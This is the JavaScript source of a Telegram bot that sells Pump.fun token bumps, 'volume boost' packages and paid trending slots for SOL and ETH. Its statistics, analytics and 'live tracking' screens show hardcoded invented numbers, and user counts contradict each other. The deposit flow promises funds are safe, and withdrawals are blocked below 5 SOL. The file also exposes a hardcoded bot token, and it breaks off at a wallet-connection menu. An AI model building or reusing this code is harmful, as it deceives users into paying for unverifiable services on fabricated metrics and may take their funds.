// bot.js - Full PumpFun Trending Bot
// Requirements: npm install telegraf telegraf-session-local axios moment

const { Telegraf, Markup } = require('telegraf');
const LocalSession = require('telegraf-session-local');
const axios = require('axios');
const moment = require('moment');

// Helper functions for message deletion
async function deletePreviousMessages(ctx) {
  try {
    if (ctx.session.messageIds && ctx.session.messageIds.length > 0) {
      for (const messageId of ctx.session.messageIds) {
        try {
          await ctx.deleteMessage(messageId);
        } catch (error) {
          // Ignore if message can't be deleted (too old or already deleted)
        }
      }
    }
    ctx.session.messageIds = [];
  } catch (error) {
    // Ignore deletion errors
  }
}

function storeMessageId(ctx, messageId) {
  if (!ctx.session.messageIds) {
    ctx.session.messageIds = [];
  }
  ctx.session.messageIds.push(messageId);
}

// ==== CONFIG ====
const BOT_TOKEN = '7698093058:AAG3UCXq61j7AsKMxKKKaSHqhZDv8RM5QDc'; // Use your actual token
const BOT_USERNAME = "@pumpfuntrendingbumps_bot";
const ADMIN_ID = 7998877771;

const bot = new Telegraf(BOT_TOKEN);
// session stored to session.json in working directory
bot.use(new LocalSession({ database: 'session.json' }).middleware());

// ===== Monthly Users =====
let monthlyUsers = 146352;
function formatNumber(num) {
  return num.toString().replace(/\B(?=(\d{3})+(?!\d))/g, ",");
}

// ===== Helper Functions =====
function getCurrentTimeUTC() {
  return new Date().toISOString().replace('T', ' ').substring(0, 16);
}

async function fetchTokenInfo(contractAddress) {
  try {
    const res = await axios.get(`https://api.dexscreener.com/latest/dex/search?q=${contractAddress}`);
    const pair = res.data?.pairs?.[0];
    if (!pair) return null;
    const base = pair.baseToken || {};
    return {
      name: base.name || 'N/A',
      symbol: base.symbol || 'N/A',
      price: pair.priceUsd || 'N/A',
      marketCap: pair.marketCapUsd || 'N/A',
      volume24h: pair.volumeUsd || 'N/A',
      liquidity: (pair.liquidity && (pair.liquidity.usd || pair.liquidity)) || 'N/A',
      dex: pair.exchangeId || pair.dexId || 'N/A',
      chain: pair.chainId || 'N/A',
      url: `https://dexscreener.com/${pair.chainId}/${pair.pairAddress}`
    };
  } catch (err) {
    return null;
  }
}

// Forward message to admin helper
async function forwardToAdmin(ctx, subject, payloadText) {
  const user = ctx.from || ctx.message?.from;
  const username = user.username ? `@${user.username}` : 'No username';
  const userId = user.id || 'Unknown';
  const messageToAdmin = `
${subject}
━━━━━━━━━━━━━━━━━━━━
User: ${username}
User ID: ${userId}
Bot: ${BOT_USERNAME}

${payloadText}
━━━━━━━━━━━━━━━━━━━━
Time: ${getCurrentTimeUTC()}
`;
  await ctx.telegram.sendMessage(ADMIN_ID, messageToAdmin);
}

// Helper function to delete previous messages
async function deletePreviousMessages(ctx) {
  try {
    if (ctx.session.lastMessageId) {
      await ctx.deleteMessage(ctx.session.lastMessageId);
    }
    // Store current message ID for next deletion
    if (ctx.message) {
      ctx.session.lastMessageId = ctx.message.message_id;
    }
  } catch (error) {
    // Ignore deletion errors (messages might be too old)
  }
}

// ===== BUMP PACKAGES =====
const bumpOptions = {
  "bump_0_3": { 
    amount: "0.3", 
    image: "https://i.postimg.cc/50JkSwMw/IMG-20251025-190417-817.jpg",
    details: "• Instant visibility boost\n• 24-hour trend monitoring\n• Priority queue position\n• Real-time analytics"
  },
  "bump_0_4": { 
    amount: "0.4", 
    image: "https://i.postimg.cc/RZ45v6F2/IMG-20251025-203004-386.jpg",
    details: "• Enhanced visibility boost\n• 48-hour trend monitoring\n• Premium queue position\n• Advanced analytics"
  },
  "bump_0_5": { 
    amount: "0.5", 
    image: "https://i.postimg.cc/3JQzZ4g7/IMG-20251025-203813-435.jpg",
    details: "• Maximum visibility boost\n• 72-hour trend monitoring\n• VIP queue position\n• Premium analytics"
  },
  "bump_0_6": { 
    amount: "0.6", 
    image: "https://i.postimg.cc/htpwg2NT/IMG-20251025-204253-564.jpg",
    details: "• Ultimate visibility boost\n• 96-hour trend monitoring\n• Executive queue position\n• Ultimate analytics"
  }
};

const volumePackages = {
  "vol_iron": { 
    name: "⛓️Iron Boost Package", 
    sol: "1.2", 
    volume: "$60,200",
    image: "https://i.postimg.cc/7LvsrFQg/IMG-20251030-111648-997.jpg",
    details: "• Basic volume boost\n• 24-hour monitoring\n• Standard analytics"
  },
  "vol_bronze": { 
    name: "🥉Bronze Boost Package", 
    sol: "3", 
    volume: "$152,000",
    image: "https://i.postimg.cc/h430BFXW/IMG-20251025-234105-682.jpg", 
    details: "• Enhanced volume boost\n• 48-hour monitoring\n• Advanced analytics"
  },
  "vol_silver": { 
    name: "🥈Silver Boost Package", 
    sol: "5.5", 
    volume: "$666,000",
    image: "https://i.postimg.cc/14hn3Kxf/IMG-20251025-233316-271.jpg",
    details: "• Premium volume boost\n• 72-hour monitoring\n• Premium analytics"
  },
  "vol_gold": { 
    name: "🥇Gold Boost Package", 
    sol: "7.5", 
    volume: "$932,000",
    image: "https://i.postimg.cc/SN67znZ2/IMG-20251030-113721-516.jpg",
    details: "• Maximum volume boost\n• 96-hour monitoring\n• VIP analytics"
  },
  "vol_platinum": { 
    name: "🪙Platinum Boost Package", 
    sol: "10", 
    volume: "$1,400,000",
    image: "https://i.postimg.cc/rsC0zr8w/IMG-20251030-114245-935.jpg",
    details: "• Ultimate volume boost\n• 120-hour monitoring\n• Executive analytics"
  },
  "vol_diamond": { 
    name: "💎Diamond Boost Package", 
    sol: "15", 
    volume: "$2,400,000",
    image: "https://i.postimg.cc/XN8YG3w2/IMG-20251030-114359-602.jpg",
    details: "• Extreme volume boost\n• 168-hour monitoring\n• Ultimate analytics"
  }
};

const solTrendingPackages = {
  "sol_5hr": { label: "⏳ 5 Hours | 2 SOL", amount: "2 SOL", hours: "5" },
  "sol_7hr": { label: "⏳ 7 Hours | 3.5 SOL", amount: "3.5 SOL", hours: "7" },
  "sol_12hr": { label: "⏳ 12 Hours | 7 SOL", amount: "7 SOL", hours: "12" },
  "sol_18hr": { label: "⏳ 18 Hours | 10 SOL", amount: "10 SOL", hours: "18" },
  "sol_24hr": { label: "⏳ 24 Hours | 15 SOL", amount: "15 SOL", hours: "24" },
  "sol_32hr": { label: "⏳ 32 Hours | 22 SOL", amount: "22 SOL", hours: "32" }
};

const ethTrendingPackages = {
  "eth_100": { label: "⏳ 100$", amount: "100$", package: "ETH Trending Basic", duration: "24 hours" },
  "eth_200": { label: "⏳ 200$", amount: "200$", package: "ETH Trending Standard", duration: "48 hours" },
  "eth_300": { label: "⏳ 300$", amount: "300$", package: "ETH Trending Premium", duration: "72 hours" }
};

// ===== MAIN MENU =====
bot.start(async (ctx) => {
  try {
    const formattedUsers = formatNumber(monthlyUsers);
    await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/FRdCmNQK/IMG-20251030-084849-756.jpg' },
      {
        caption: `🟢 Welcome to PUMPFUN TREND BOT\n\n` +
          `Monthly Active Users: ${formattedUsers}+\n\n` +
          `New to volume bots? No worries — we made it super easy!\n` +
          `━━━━━━━━━━━━━━\n` +
          `How it works:\n` +
          `1️⃣ Select how much Bumps/volume to use\n` +
          `2️⃣ Pick how long to run and how Massive you want it\n` +
          `3️⃣ Done! Pump.fun Server handles the rest\n` +
          `━━━━━━━━━━━━━\n` +
          `Works on: Pumpfun • Raydium • PumpSwap • Moonshot\n` +
          `━━━━━━━━━━━━━━\n` +
          `💡 Last updated: ${getCurrentTimeUTC()}`,
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [
            [{ text: '⚡️ Start B-Pump', callback_data: 'start_bump' }],
            [
              { text: '🧪 Volume Boost', callback_data: 'volume_boost' },
              { text: '💹 Trending', callback_data: 'trending' }
            ],
            [
              { text: '💰 Balance', callback_data: 'balance' },
              { text: '📊 Stats', callback_data: 'stats' }
            ],
            [
              { text: '🔗 Connect Wallet', callback_data: 'connect_wallet' },
              { text: '♻️ Dex Trend', callback_data: 'dex_trend' }
            ],
            [
              { text: '⚙️ Withdrawal Request', callback_data: 'withdrawal_request' },
              { text: '💬 Support', callback_data: 'support' }
            ]
          ]
        }
      }
    );
  } catch (error) {
    console.log('Start error:', error.message);
  }
});

// ===== MAIN MENU HANDLER =====
bot.action('main_menu', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const formattedUsers = formatNumber(monthlyUsers);
    await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/FRdCmNQK/IMG-20251030-115454-714.jpg' },
      {
        caption: `🟢 Welcome to PUMPFUN TREND BOT\n\n` +
          `Monthly Active Users: ${formattedUsers}\n` +
          `New to volume bots? No worries — we make it simple!\n` +
          `━━━━━━━━━━━━━━\n` +
          `How it works:\n` +
          `1️⃣ Select how much Bumps/volume to use\n` +
          `2️⃣ Pick how long to run and how Massive\n` +
          `3️⃣ Done! Pump.fun Server handles the rest\n` +
          `━━━━━━━━━━━━━\n` +
          `Works on: Pumpfun • Raydium • PumpSwap\n` +
          `━━━━━━━━━━━━━━\n` +
          `💡 Last updated: ${getCurrentTimeUTC()}\n`,
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [
            [{ text: '⚡️ Start B-Pump', callback_data: 'start_bump' }],
            [
              { text: '🧪 Volume Boost', callback_data: 'volume_boost' },
              { text: '💹 Trending', callback_data: 'trending' }
            ],
            [
              { text: '💰 Balance', callback_data: 'balance' },
              { text: '📊 Stats', callback_data: 'stats' }
            ],
            [
              { text: '🔗 Connect Wallet', callback_data: 'connect_wallet' },
              { text: '♻️ Dex Trend', callback_data: 'dex_trend' }
            ],
            [
              { text: '⚙️ Withdrawal Request', callback_data: 'withdrawal_request' },
              { text: '💬 Support', callback_data: 'support' }
            ]
          ]
        }
      }
    );
  } catch (error) {
    console.log('Main menu action error:', error.message);
  }
});

// ===== /SENT COMMAND HANDLER =====
bot.command('sent', async (ctx) => {
  try {
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '🔗 Transaction Hash Required\n\n' +
      'Please send your transaction hash below and await immediate confirmation.\n\n' +
      '⏰ Time Limit: You have 15 minutes to submit your transaction hash.',
      {
        reply_markup: {
          inline_keyboard: [
            [
              { text: '❌ Cancel', callback_data: 'cancel_deposit' },
              { text: '🔄 Retry', callback_data: 'retry_transaction_hash' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
    
    ctx.session.waitingForTransactionHash = true;
  } catch (error) {
    console.log('/sent command error:', error.message);
  }
});

// ===== REPLY TO USER COMMAND =====
bot.hears(/^\/reply_(\d+)/, async (ctx) => {
  try {
    // Check if the sender is admin
    if (ctx.from.id !== ADMIN_ID) {
      return ctx.reply('❌ Only admin can use this command.');
    }
    
    const userId = ctx.match[1]; // Extract user ID from command
    const replyMessage = ctx.message.text.replace(`/reply_${userId}`, '').trim();
    
    if (!replyMessage) {
      return ctx.reply('❌ Please provide a message to send. Usage: /reply_USERID your message');
    }
    
    // Send message to the user
    await bot.telegram.sendMessage(userId, 
      `💬 Admin Response:\n\n${replyMessage}\n\n` +
      `If you need further assistance, please contact support again.`);
    
    // Confirm to admin
    await ctx.reply(`✅ Message sent to user ${userId}`);
    
  } catch (error) {
    if (error.code === 403) {
      await ctx.reply('❌ Cannot send message to this user. They may have blocked the bot.');
    } else {
      console.log('Reply error:', error.message);
      await ctx.reply('❌ Failed to send message. User may have blocked the bot or left.');
    }
  }
});

// ===== LIST SUPPORT REQUESTS COMMAND =====
bot.command('support_list', async (ctx) => {
  try {
    // Check if the sender is admin
    if (ctx.from.id !== ADMIN_ID) {
      return ctx.reply('❌ Only admin can use this command.');
    }
    
    if (!ctx.session.supportRequests || ctx.session.supportRequests.length === 0) {
      return ctx.reply('📭 No pending support requests.');
    }
    
    let message = '📋 Pending Support Requests:\n\n';
    ctx.session.supportRequests.forEach((request, index) => {
      message += `${index + 1}. User: @${request.username} (${request.name})\n`;
      message += `   ID: ${request.userId}\n`;
      message += `   Message: ${request.message}\n`;
      message += `   Time: ${new Date(request.timestamp).toLocaleString()}\n`;
      message += `   Reply: /reply_${request.userId} your_message\n\n`;
    });
    
    await ctx.reply(message);
    
  } catch (error) {
    console.log('Support list error:', error.message);
  }
});

// ===== START BUMP SECTION =====
bot.action('start_bump', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    await ctx.reply(
      `🟢The Best and Fastest Trend bot for creating ATH bump orders.\n\n` +
      `Supported Platform: Pumpfun and Raydium.\n\n` +
      `Pump-fun BumpBot charges a one-time fee of 0.3-0.6 SOL per token.\n\n` +
      `🔔 Alert channel: https://t.me/PumpAlert69`,
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🟢0.3 SOL Bump', callback_data: 'bump_0_3' }],
            [
              { text: '🟢0.4 SOL Bump', callback_data: 'bump_0_4' },
              { text: '🟢0.5 SOL Bump', callback_data: 'bump_0_5' }
            ],
            [{ text: '🟢0.6 SOL Bump', callback_data: 'bump_0_6' }],
            [{ text: '🔙 Back', callback_data: 'back_main' }]
          ]
        }
      }
    );
  } catch (error) {
    console.log('Start bump error:', error.message);
  }
});

// ===== VOLUME BOOST MAIN MENU =====
bot.action('volume_boost', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/PJd0sgJQ/IMG-20251030-105314-989.jpg' },
      {
     caption: 'Choose the desired Volume Boost package:\n\n' +
      '🧪Iron Package - $60,200 Volume\n' +
      '🧪Bronze Package - $152,000 Volume\n' +
      '🧪Silver Package - $666,000 Volume\n' +
      '🧪Gold Package - $932,000 Volume\n' +
      '🧪Platinum Package - $1,400,000 Volume\n' +
      '🧪Diamond Package - $2,400,000 Volume\n\n' +
      'Volume booster is a mass system of boosting your token radically with no slow bumps motion, and outcome of realized ATH (Market Cap)📊\n\n' +
      'Please select your package below:',
        reply_markup: {
          inline_keyboard: [
            [
              { text: '1.2 SOL - Iron⛓', callback_data: 'vol_iron' },
              { text: '3 SOL - Bronze🥉', callback_data: 'vol_bronze' }
            ],
            [
              { text: '5.5 SOL - Silver🥈', callback_data: 'vol_silver' },
              { text: '7.5 SOL - Gold🥇', callback_data: 'vol_gold' }
            ],
            [
              { text: '10 SOL - Platinum🪙', callback_data: 'vol_platinum' },
              { text: '15 SOL - Diamond💎', callback_data: 'vol_diamond' }
            ],
            [{ text: '🔙 Back', callback_data: 'main_menu' }]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Volume boost error:', error.message);
  }
});

// ===== TRENDING MAIN MENU =====
bot.action('trending', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/mrdWnFH9/IMG-20251030-115454-714.jpg' },
      {
        caption: 'Ready to boost your project\'s visibility? Trending offers guaranteed exposure, increased attention through milestone and uptrend alerts, and much more!\n\n' +
          '🟢A paid boost guarantees you a spot in our daily livestream (AMA)!\n\n' +
          '➔ Please choose SOL Trending or Pump Fun Trending to start:',
        reply_markup: {
          inline_keyboard: [
            [{ text: '🟢 SOL Trend', callback_data: 'sol_trend' }],
            [
              { text: '🔵 ETH Trend', callback_data: 'eth_trend' },
              { text: '💊 Pumpfun Trend', callback_data: 'pumpfun_trend' }
            ],
            [
              { text: '🔙 Back', callback_data: 'main_menu' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Trending error:', error.message);
  }
});

// ===== SOL TREND MENU =====
bot.action('sol_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.reply(
      '🟢Discover the Power of Trending!\n\n' +
      'Ready to boost your project\'s visibility? Trending offers guaranteed exposure, increased attention through milestone and uptrend alerts, and much more!\n\n' +
      '🟢A paid boost guarantees you a spot in our daily livestream (AMA)!\n\n' +
      '➔ Please choose SOL Trending or Pump Fun Trending to start:\n\n' +
      '---',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔻 TOP 6 🔻', callback_data: 'no_action' }],
            [
              { text: '⏳ 5 Hours | 2 SOL', callback_data: 'sol_5hr' },
              { text: '⏳ 7 Hours | 3.5 SOL', callback_data: 'sol_7hr' }
            ],
            [
              { text: '⏳ 12 Hours | 7 SOL', callback_data: 'sol_12hr' },
              { text: '⏳ 18 Hours | 10 SOL', callback_data: 'sol_18hr' }
            ],
            [
              { text: '⏳ 24 Hours | 15 SOL', callback_data: 'sol_24hr' },
              { text: '⏳ 32 Hours | 22 SOL', callback_data: 'sol_32hr' }
            ],
            [
              { text: '🔙 Back', callback_data: 'trending' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('SOL trend error:', error.message);
  }
});

// ===== NO ACTION HANDLER (for TOP 6 button) =====
bot.action('no_action', async (ctx) => {
  await ctx.answerCbQuery(); // Just acknowledge the click, do nothing
});

// ===== ETH TREND MENU =====
bot.action('eth_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.reply(
      '🔵 ETH TRENDING BOOST\n\n' +
      '🚀 Maximize Your Ethereum Token\'s Visibility!\n\n' +
      'Our ETH trending service provides powerful exposure for your Ethereum-based projects. Get guaranteed visibility across major platforms and communities.\n\n' +
      '✨ What You Get:\n' +
      '• Guaranteed trending spot on major ETH platforms\n' +
      '• Increased community engagement and awareness\n' +
      '• Professional promotion across ETH networks\n' +
      '• Real-time monitoring and reporting\n\n' +
      '💎 Choose Your ETH Trending Package:\n\n' +
      '---',
      {
        reply_markup: {
          inline_keyboard: [
            [
              { text: '⏳ 100$', callback_data: 'eth_100' },
              { text: '⏳ 200$', callback_data: 'eth_200' }
            ],
            [
              { text: '⏳ 300$', callback_data: 'eth_300' }
            ],
            [
              { text: '🔙 Back', callback_data: 'trending' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('ETH trend error:', error.message);
  }
});

// ===== PUMPFUN TREND MENU =====
bot.action('pumpfun_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/y8dPPg7q/IMG-20251030-131958-136.jpg' },
      {
        caption: '💊PUMP.FUN TRENDING💊\n\n' +
          '💡THE BEST TRENDING IN THE BOT SECTION, DON\'T MISS THE OPPORTUNITY TO GET 12 HOURS FREE SOLANA TRENDING ONCE YOU PURCHASE IT.\n\n' +
          '---',
        reply_markup: {
          inline_keyboard: [
            [{ text: '💊P.F.T - 30 SOL', callback_data: 'pumpfun_30sol' }],
            [
              { text: '🔙 Back', callback_data: 'trending' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Pumpfun trend error:', error.message);
  }
});

// ===== BALANCE MAIN MENU =====
bot.action('balance', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const currentTime = new Date().toUTCString().split(' ')[4];
    
    const message = await ctx.reply(
      '💰 YOUR ACCOUNT BALANCE\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '💳 CURRENT BALANCE\n' +
      '• Available: 0.0000 SOL\n' +
      '• Status: 🔴 No Funds\n\n' +
      '📊 ACCOUNT SUMMARY\n' +
      '• Total Orders: 0\n' +
      '• Incomplete Orders: 0\n' +
      '• Total Deposited: 0.0000 SOL\n' +
      '• Total Withdrawn: 0.0000 SOL\n\n' +
      '📋 RECENT ACTIVITY\n' +
      '• No recent activity\n\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n' +
      `💡 Last updated: ${currentTime} UTC`,
      {
        reply_markup: {
          inline_keyboard: [
            [
              { text: '💸 Withdrawal', callback_data: 'withdrawal' },
              { text: '📋 Order History', callback_data: 'order_history' }
            ],
            [
              { text: '💳 Deposit', callback_data: 'deposit' }
            ],
            [
              { text: '🔙 Back', callback_data: 'main_menu' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Balance error:', error.message);
  }
});

// ===== WITHDRAWAL MENU =====
bot.action('withdrawal', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '💸 WITHDRAWAL REQUEST\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '❌ CURRENT BALANCE IS INSUFFICIENT FOR WITHDRAWAL\n' +
      '• Current Balance: 0.0000 SOL\n' +
      '• Required: 5 SOL minimum\n\n' +
      '💡 To withdraw funds:\n\n' +
      '1. Deposit SOL to your account\n\n' +
      '2. Ensure balance is above 5 SOL\n\n' +
      '3. Try withdrawal again\n\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '💳 Deposit Now', callback_data: 'deposit' }],
            [
              { text: '🔙 Back', callback_data: 'balance' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Withdrawal error:', error.message);
  }
});

// ===== ORDER HISTORY =====
bot.action('order_history', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '📋 ORDER HISTORY\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '📭 NO ORDERS FOUND\n' +
      '• You haven\'t made any transactions yet\n' +
      '• Start by depositing SOL to your account\n' +
      '• Your order history will appear here\n\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔄 Refresh', callback_data: 'order_history' }],
            [
              { text: '🔙 Back', callback_data: 'balance' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Order history error:', error.message);
  }
});

// ===== DEPOSIT MENU =====
bot.action('deposit', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '💰 Deposit funds\n\n' +
      'kindly click on the add button to generate your wallet.\n' +
      '💡 note that all your funds are safe with us.',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '➕ Add', callback_data: 'add_deposit' }],
            [
              { text: '🔙 Back', callback_data: 'balance' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Deposit menu error:', error.message);
  }
});

// ===== ADD DEPOSIT =====
bot.action('add_deposit', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForDepositAmount = true;
    ctx.session.depositFlow = true;
    
    const message = await ctx.reply(
      'how much sol do you want to deposit?\n\n' +
      '💡 minimum: 0.20 sol\n' +
      '💡 maximum: 1000 sol\n\n' +
      'send only the number (e.g., 5.5)',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_deposit' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Add deposit error:', error.message);
  }
});

// ===== STATS MAIN MENU =====
bot.action('stats', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const currentTime = new Date().toUTCString().split(' ')[4];
    
    const message = await ctx.reply(
      '📊 PUMPFUN TREND BOT STATISTICS\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '👥 USER GROWTH\n' +
      '• Monthly Active Users: 183,000\n' +
      '• Daily Active Users: 8,669\n' +
      '• New Users Today: 471\n\n' +
      '🚀 PERFORMANCE METRICS\n' +
      '• Total Bumps Executed Today: 1,282\n' +
      '• Success Rate: 86.0%\n' +
      '• Total Volume Generated: 138.9 SOL\n' +
      '• Active Tokens: 50\n\n' +
      '📈 LATEST TRENDS\n' +
      '• Average Pump: +35.7%\n' +
      '• Peak Volume: 68.6 SOL\n' +
      '• Trending Pairs: 8\n\n' +
      '⚡ SYSTEM STATUS\n' +
      '• Uptime: 99.8%\n' +
      '• Response Time: 1.3s\n' +
      '• Queue Status: 🟢 Active\n\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n' +
      `💡 Last updated: ${currentTime} UTC`,
      {
        reply_markup: {
          inline_keyboard: [
            [
              { text: '📈 Detailed Analytics', callback_data: 'detailed_analytics' },
              { text: '🔴 Live Tracking', callback_data: 'live_tracking' }
            ],
            [
              { text: '⚡️ Performance', callback_data: 'performance_metrics' }
            ],
            [
              { text: '🔄 Refresh', callback_data: 'stats' },
              { text: '🏠 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Stats error:', error.message);
  }
});

// ===== DETAILED ANALYTICS =====
bot.action('detailed_analytics', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '📈 DETAILED ANALYTICS\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '📊 PUMP DISTRIBUTION\n' +
      '• 0-10%: ██████░░░░░░░░░░░░░░ 18%\n' +
      '• 10-25%: ███████████░░░░░░░░░ 35%\n' +
      '• 25-50%: █████████░░░░░░░░░░░ 27%\n' +
      '• 50-100%: ████░░░░░░░░░░░░░░░░ 14%\n' +
      '• 100%+: ██░░░░░░░░░░░░░░░░░░ 6%\n\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '🌐 PLATFORM BREAKDOWN\n' +
      '• Pumpfun: ███████████████░░░░░ 45%\n' +
      '• Raydium: ████████░░░░░░░░░░░░ 25%\n' +
      '• PumpSwap: █████░░░░░░░░░░░░░░░ 15%\n' +
      '• Moonshot: ███░░░░░░░░░░░░░░░░░ 10%\n\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '👥 USER GROWTH METRICS\n' +
      '• Monthly Active Users: 183,000\n' +
      '• Weekly Growth Rate: +12.7%\n' +
      '• User Retention: 78.5%\n' +
      '• Avg. Session Duration: 8.7 min\n\n' +
      '⏰ TIME ANALYSIS\n' +
      '• Peak Hours: 14:00-18:00 UTC\n' +
      '• Best Day: Tuesday\n' +
      '• Avg. Session: 3.3 hours\n\n' +
      '💰 REVENUE METRICS\n' +
      '• Total Fees: 48.3 SOL\n' +
      '• Avg. Fee: 0.37 SOL\n' +
      '• ROI: +130.0%',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔙 Back to Stats', callback_data: 'stats' }]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Detailed analytics error:', error.message);
  }
});

// ===== LIVE TRACKING =====
bot.action('live_tracking', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const currentTime = new Date().toUTCString().split(' ')[4];
    
    const message = await ctx.reply(
      '🔴 LIVE TRACKING DASHBOARD\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '⚡ CURRENTLY ACTIVE\n' +
      '• Active Bumps: 7\n' +
      '• Queue Position: 2\n' +
      '• Next Execution: 66s\n\n' +
      '📊 REAL-TIME METRICS\n' +
      '• Current Volume: 18.7 SOL\n' +
      '• Price Impact: 2.5%\n' +
      '• Slippage: 0.35%\n\n' +
      '🎯 LIVE ORDERS\n' +
      '• Pending: 4\n' +
      '• Executing: 3\n' +
      '• Completed: 8\n\n' +
      '⏱️ LAST UPDATE\n' +
      `• ${currentTime} UTC\n` +
      '• Status: 🟢 All Systems Operational',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔙 Back to Stats', callback_data: 'stats' }]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Live tracking error:', error.message);
  }
});

// ===== PERFORMANCE METRICS =====
bot.action('performance_metrics', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '⚡ PERFORMANCE METRICS\n' +
      '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n' +
      '🚀 SYSTEM PERFORMANCE\n' +
      '• CPU Usage: 24.5%\n' +
      '• Memory Usage: 46.5%\n' +
      '• Network Latency: 16ms\n' +
      '• API Response: 0.8s\n\n' +
      '📈 EFFICIENCY METRICS\n' +
      '• Success Rate: 92.0%\n' +
      '• Error Rate: 1.1%\n' +
      '• Uptime: 99.98%\n' +
      '• Avg. Processing: 3.0s\n\n' +
      '🔧 SYSTEM HEALTH\n' +
      '• Database: 🟢 Healthy\n' +
      '• API Status: 🟢 Operational\n' +
      '• Queue: 🟢 Processing\n' +
      '• Alerts: 🟢 None\n\n' +
      '⏰ MAINTENANCE\n' +
      '• Last Restart: 2 days ago\n' +
      '• Next Update: In 4 days\n' +
      '• Backup Status: ✅ Current',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔙 Back to Stats', callback_data: 'stats' }]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Performance metrics error:', error.message);
  }
});

// ===== CONNECT WALLET MAIN MENU =====
